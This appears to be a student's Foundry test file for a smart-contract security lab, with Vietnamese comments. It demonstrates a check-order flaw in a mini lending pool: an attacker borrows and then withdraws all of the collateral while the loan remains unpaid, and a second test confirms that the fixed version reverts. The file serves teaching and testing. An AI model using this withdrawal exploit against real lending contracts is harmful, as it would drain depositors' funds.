// Nguyễn Thị Trà My_23127428
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {Test} from "forge-std/Test.sol";
import {MiniLending} from "../src/lab5-check-order/MiniLending.sol";
import {MiniLendingFixed} from "../src/lab5-check-order/MiniLendingFixed.sol";

contract Lab5CheckOrderTest is Test {
    MiniLending pool;
    MiniLendingFixed poolFixed;
    address attacker = makeAddr("attacker");

    function setUp() public {
        pool = new MiniLending{value: 100 ether}(); // quy co san 100 ether de cho vay
        poolFixed = new MiniLendingFixed{value: 100 ether}(); // quy co san 100 ether de cho vay
        vm.deal(attacker, 15 ether);
    }

    function test_AttackWorksOnVulnerable() public {
        vm.startPrank(attacker);
        pool.depositCollateral{value: 15 ether}(); // the chap 15 ether
        pool.borrow(10 ether); // vay 10 ether, vua du 150%

        // TODO: lay lai ca 15 ether the chap ma khong tra no.
        // Goi y: doc ky thu tu cac dong trong withdrawCollateral.
        pool.withdrawCollateral(15 ether);
        vm.stopPrank();

        // TODO: kiem tra attacker.balance == 25 ether va van con no 10 ether
        assertEq(attacker.balance, 25 ether);
        assertEq(pool.collateral(attacker), 0);
        assertEq(pool.debt(attacker), 10 ether); // van con no 10 ether

    }

    // TODO: viet test_AttackFailsOnFixed().
    function test_AttackFailsOnFixed() public{
        vm.startPrank(attacker);
        poolFixed.depositCollateral{value: 15 ether}(); // the chap 15 ether
        poolFixed.borrow(10 ether); // vay 10 ether, vua du 150%

        vm.expectRevert("Position not healthy");
        poolFixed.withdrawCollateral(15 ether); 
        vm.stopPrank();

        assertEq(attacker.balance, 10 ether);
        assertEq(poolFixed.collateral(attacker), 15 ether);

    }
}
